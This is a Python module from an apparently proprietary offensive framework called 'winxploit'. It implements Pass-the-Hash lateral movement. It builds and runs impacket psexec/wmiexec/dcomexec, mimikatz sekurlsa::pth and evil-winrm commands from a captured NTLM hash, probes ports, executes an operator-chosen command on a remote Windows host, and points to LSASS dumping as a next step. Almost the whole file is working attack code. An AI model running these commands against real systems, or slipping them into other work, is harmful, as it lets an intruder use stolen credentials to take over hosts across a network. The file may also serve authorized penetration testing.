"""
winxploit.modules.lateral.pass_the_hash - Pass-the-Hash Wrapper
================================================================

Implements the Pass-the-Hash (PtH) technique as a wrapper around
Winxploit's lateral movement modules.  Instead of authenticating with
a plaintext password, the module configures the selected transport
(SMB, WMI, WinRM, or DCOM) to use an NTLM hash directly.

**Mechanism**: Pass-the-Hash exploits the NTLM authentication protocol's
design where the actual password is never transmitted -- only its hash.
By injecting the NTLM hash into the authentication process, an attacker
can authenticate as any user whose hash they possess without knowing
the plaintext password.

This module acts as a convenience wrapper that:
1. Accepts an NTLM hash and target transport.
2. Configures the appropriate lateral movement module with hash-based auth.
3. Delegates execution to the underlying module.

OPSEC considerations:
    - **Varies by transport**: The OPSEC profile depends on the selected
      transport (SMB, WMI, WinRM, DCOM).
    - NTLM authentication events are logged (Event ID 4624, 4625).
    - Pass-the-Hash detection rules look for specific NTLM patterns.
    - Some EDR products can detect tools injecting hashes into LSASS.

Prerequisites:
    - A valid NTLM hash (LM:NT or :NT format).
    - Target host accessible over the selected transport.
    - Target account must have appropriate privileges.

MITRE ATT&CK:
    - T1550.002 (Use Alternate Authentication Material: Pass the Hash)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

_TRANSPORT_PORTS = {
    "smb": 445,
    "wmi": 135,
    "winrm": 5985,
    "dcom": 135,
}

_TRANSPORT_MODULES = {
    "smb": "lateral/psexec",
    "wmi": "lateral/wmiexec",
    "winrm": "lateral/winrm",
    "dcom": "lateral/dcomexec",
}

# Impacket-style pass-the-hash command template
_IMPACKET_PTH_SMB = (
    'python3 -m impacket.psexec '
    '-hashes {lm_hash}:{nt_hash} '
    '{domain}/{username}@{host} "{command}"'
)

_IMPACKET_PTH_WMI = (
    'python3 -m impacket.wmiexec '
    '-hashes {lm_hash}:{nt_hash} '
    '{domain}/{username}@{host} "{command}"'
)

_IMPACKET_PTH_DCOM = (
    'python3 -m impacket.dcomexec '
    '-hashes {lm_hash}:{nt_hash} '
    '{domain}/{username}@{host} "{command}"'
)

# PowerShell pass-the-hash via sekurlsa::pth
_MIMIKATZ_PTH = (
    'sekurlsa::pth /user:{username} /domain:{domain} '
    '/ntlm:{nt_hash} /run:"{command}"'
)

# WinRM with hash-based authentication
_PS_WINRM_PTH = (
    'powershell.exe -NoProfile -Command "'
    "Invoke-Command -ComputerName '{host}' "
    "-ScriptBlock {{ {command} }} "
    "-Authentication NegotiateWithImplicitCredential"
    '"'
)


class PassTheHashModule(BaseModule):
    """Pass-the-Hash lateral movement wrapper.

    This module wraps Winxploit's lateral movement modules to provide
    hash-based authentication (Pass-the-Hash) across multiple transports:

    - **SMB**: Uses PsExec-style execution with NTLM hash auth.
    - **WMI**: Uses WMI execution with hash-based DCOM authentication.
    - **WinRM**: Uses WinRM with hash-injected NTLM.
    - **DCOM**: Uses DCOM execution with hash-based authentication.

    The module accepts an NTLM hash and automatically configures the
    selected transport module for hash-based authentication.  It supports
    both ``LM:NT`` and ``:NT`` hash formats.

    **Workflow**:
    1. Parse and validate the NTLM hash.
    2. Determine the target transport and default port.
    3. Inject the hash into the authentication process.
    4. Execute the command via the selected transport.
    """

    # -- Module metadata ----------------------------------------------------

    name = "lateral/pass_the_hash"
    description = (
        "Pass-the-Hash wrapper -- use NTLM hash with any supported "
        "lateral movement transport (SMB, WMI, WinRM, DCOM)"
    )
    authors = [
        "Hackchive Labs",
    ]
    references = [
        "https://attack.mitre.org/techniques/T1550/002/",
        "https://www.ired.team/offensive-security/lateral-movement/lateral-movement-via-psexec",
        "https://github.com/fortra/impacket",
    ]
    mitre_attack = ["T1550.002"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.NONE
    opsec_rating = OpsecRating.MEDIUM
    opsec_artifacts = [
        "NTLM authentication events (Event ID 4624, 4625)",
        "Transport-specific artifacts (varies by selected transport)",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = False
    evasion_chain: list[str] = []

    # -- Internal state -----------------------------------------------------

    _lm_hash: str = ""
    _nt_hash: str = ""

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="RHOST",
            description="Target host IP address or hostname",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="USERNAME",
            description="Username for authentication",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="NTLM_HASH",
            description=(
                "NTLM hash in LM:NT or :NT format "
                "(e.g., aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0)"
            ),
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="DOMAIN",
            description="Windows domain (use '.' for local authentication)",
            option_type=OptionType.STRING,
            required=False,
            default=".",
        )
        self.register_option(
            name="TRANSPORT",
            description="Lateral movement transport to use",
            option_type=OptionType.ENUM,
            required=True,
            default="smb",
            choices=["smb", "wmi", "winrm", "dcom"],
        )
        self.register_option(
            name="COMMAND",
            description="Command to execute on the remote host",
            option_type=OptionType.STRING,
            required=True,
            default="whoami",
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Validate the hash format and test transport connectivity.

        Probes:
        1. Parse and validate the NTLM hash format.
        2. Determine the target port for the selected transport.
        3. Test TCP connectivity to the transport port.
        """
        rhost = self.get_option("RHOST")
        ntlm_hash = self.get_option("NTLM_HASH")
        transport = self.get_option("TRANSPORT")

        # Validate hash format
        if not self._parse_hash(ntlm_hash):
            return CheckResult.not_vulnerable(
                details=(
                    f"Invalid NTLM hash format: {ntlm_hash}. "
                    f"Expected LM:NT or :NT format."
                )
            )

        # Determine port
        port = _TRANSPORT_PORTS.get(transport, 445)

        try:
            port_open = await self._check_port(session, rhost, port)
            if not port_open:
                return CheckResult.not_vulnerable(
                    details=(
                        f"Transport port {port} ({transport}) is not "
                        f"reachable on {rhost}"
                    )
                )

            return CheckResult.likely_vulnerable(
                confidence=0.8,
                details=(
                    f"NTLM hash is valid, transport port {port} "
                    f"({transport}) is accessible on {rhost}. "
                    f"Pass-the-Hash can be attempted."
                ),
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(details=f"Check failed: {exc}")

    async def run(self, session: Any) -> ModuleResult:
        """Execute Pass-the-Hash lateral movement.

        Execution flow:
        1. Parse and validate the NTLM hash.
        2. Determine the transport and build the execution command.
        3. Inject the hash and execute.
        4. Collect and return results.
        """
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        output_lines.append("=" * 70)
        output_lines.append("  Pass-the-Hash -- NTLM Hash-Based Lateral Movement")
        output_lines.append("=" * 70)
        output_lines.append("")

        try:
            self.ensure_valid()
        except Exception as exc:
            return ModuleResult.failure(error=str(exc))

        rhost = self.get_option("RHOST")
        username = self.get_option("USERNAME")
        ntlm_hash = self.get_option("NTLM_HASH")
        domain = self.get_option("DOMAIN") or "."
        transport = self.get_option("TRANSPORT")
        command = self.get_option("COMMAND")

        # Parse hash
        if not self._parse_hash(ntlm_hash):
            return ModuleResult.failure(
                error=f"Invalid NTLM hash format: {ntlm_hash}"
            )

        port = _TRANSPORT_PORTS.get(transport, 445)
        target_module = _TRANSPORT_MODULES.get(transport, "lateral/psexec")

        try:
            # -- Step 1: Display configuration ---------------------------------
            output_lines.append(f"[*] Target: {rhost}")
            output_lines.append(f"[*] Username: {domain}\\{username}")
            output_lines.append(f"[*] Hash: {self._lm_hash[:8]}...:{self._nt_hash[:8]}...")
            output_lines.append(f"[*] Transport: {transport} (port {port})")
            output_lines.append(f"[*] Underlying module: {target_module}")
            output_lines.append(f"[*] Command: {command}")
            output_lines.append("")

            # -- Step 2: Test connectivity ------------------------------------
            output_lines.append(f"[*] Testing connectivity to {rhost}:{port} ...")

            port_open = await self._check_port(session, rhost, port)
            if not port_open:
                return ModuleResult.failure(
                    error=(
                        f"Transport port {port} ({transport}) is not "
                        f"reachable on {rhost}"
                    ),
                    output="\n".join(output_lines),
                )

            output_lines.append(f"[+] Port {port} is accessible")
            output_lines.append("")

            # -- Step 3: Execute via appropriate transport ----------------------
            output_lines.append(
                f"[*] Executing Pass-the-Hash via {transport} ..."
            )

            exec_result = await self._execute_pth(
                session, rhost, port, username, domain,
                self._lm_hash, self._nt_hash, transport, command,
            )

            if not exec_result["success"]:
                return ModuleResult.failure(
                    error=f"Pass-the-Hash failed: {exec_result['error']}",
                    output="\n".join(output_lines),
                )

            output_lines.append("[+] Pass-the-Hash execution completed")
            output_lines.append("")

            cmd_output = exec_result.get("output", "")
            if cmd_output:
                output_lines.append("[+] Command output:")
                output_lines.append("-" * 40)
                output_lines.append(cmd_output)
                output_lines.append("-" * 40)
            else:
                output_lines.append("[*] No output captured")

            output_lines.append("")

            # Record artifacts
            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.FILE,
                    path=f"PtH via {transport} to {rhost}",
                    action=ArtifactAction.CREATED,
                    description=(
                        f"Pass-the-Hash via {transport} to {rhost} "
                        f"as {domain}\\{username}"
                    ),
                )
            )

        except Exception as exc:
            return ModuleResult.failure(
                error=f"Pass-the-Hash failed: {exc}",
                output="\n".join(output_lines),
            )

        output_lines.append("=" * 70)
        output_lines.append("  Pass-the-Hash COMPLETE")
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "target": rhost,
                "username": f"{domain}\\{username}",
                "transport": transport,
                "port": port,
                "command": command,
                "command_output": cmd_output if cmd_output else "",
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1550.002"],
            next_recommended=[
                "lateral/pass_the_ticket",
                "lateral/overpass_the_hash",
                "harvest/lsass/minidump",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    # ======================================================================
    # Internal helpers
    # ======================================================================

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return ``(stdout, stderr, return_code)``."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    async def _check_port(
        self, session: Any, host: str, port: int
    ) -> bool:
        """Test TCP connectivity to host:port."""
        cmd = (
            f'powershell.exe -NoProfile -Command "'
            f"$t = New-Object Net.Sockets.TcpClient; "
            f"try {{ $t.Connect('{host}', {port}); "
            f"Write-Output 'OPEN'; $t.Close() }} "
            f"catch {{ Write-Output 'CLOSED' }}"
            f'"'
        )
        stdout, _, _ = await self._exec(session, cmd)
        return "OPEN" in stdout.upper()

    def _parse_hash(self, ntlm_hash: str) -> bool:
        """Parse an NTLM hash string and store LM/NT components.

        Accepts formats:
        - ``LM_HASH:NT_HASH`` (32 chars each)
        - ``:NT_HASH`` (NT hash only)
        - ``NT_HASH`` (NT hash only, no colon)

        Returns:
            ``True`` if the hash was parsed successfully.
        """
        if not ntlm_hash:
            return False

        if ":" in ntlm_hash:
            parts = ntlm_hash.split(":", 1)
            self._lm_hash = parts[0] if parts[0] else "aad3b435b51404eeaad3b435b51404ee"
            self._nt_hash = parts[1]
        else:
            self._lm_hash = "aad3b435b51404eeaad3b435b51404ee"
            self._nt_hash = ntlm_hash

        # Basic validation: NT hash should be 32 hex chars
        if len(self._nt_hash) != 32:
            return False

        try:
            int(self._nt_hash, 16)
        except ValueError:
            return False

        return True

    async def _execute_pth(
        self,
        session: Any,
        host: str,
        port: int,
        username: str,
        domain: str,
        lm_hash: str,
        nt_hash: str,
        transport: str,
        command: str,
    ) -> dict[str, Any]:
        """Execute Pass-the-Hash via the selected transport.

        Returns:
            dict with ``success`` (bool), ``error`` (str), ``output`` (str).
        """
        try:
            if transport == "smb":
                pth_cmd = _IMPACKET_PTH_SMB.format(
                    lm_hash=lm_hash, nt_hash=nt_hash,
                    domain=domain, username=username,
                    host=host, command=command,
                )
            elif transport == "wmi":
                pth_cmd = _IMPACKET_PTH_WMI.format(
                    lm_hash=lm_hash, nt_hash=nt_hash,
                    domain=domain, username=username,
                    host=host, command=command,
                )
            elif transport == "dcom":
                pth_cmd = _IMPACKET_PTH_DCOM.format(
                    lm_hash=lm_hash, nt_hash=nt_hash,
                    domain=domain, username=username,
                    host=host, command=command,
                )
            elif transport == "winrm":
                # WinRM PtH requires credential injection first
                # Use evil-winrm style or PowerShell with injected creds
                pth_cmd = (
                    f"evil-winrm -i {host} -u {username} "
                    f"-H {nt_hash} -c '{command}'"
                )
            else:
                return {
                    "success": False,
                    "error": f"Unknown transport: {transport}",
                    "output": "",
                }

            stdout, stderr, rc = await self._exec(session, pth_cmd)

            if rc != 0:
                error_msg = stderr.strip() or stdout.strip() or f"Exit code {rc}"
                # Check if output was still produced
                if stdout and len(stdout.strip()) > 10:
                    return {
                        "success": True,
                        "error": "",
                        "output": stdout.strip(),
                    }
                return {"success": False, "error": error_msg, "output": ""}

            return {
                "success": True,
                "error": "",
                "output": stdout.strip() if stdout else "",
            }

        except Exception as exc:
            return {"success": False, "error": str(exc), "output": ""}

    @staticmethod
    def format_hash(lm_hash: str, nt_hash: str) -> str:
        """Format LM:NT hash pair for display."""
        return f"{lm_hash}:{nt_hash}"

    @staticmethod
    def empty_lm_hash() -> str:
        """Return the standard empty LM hash."""
        return "aad3b435b51404eeaad3b435b51404ee"
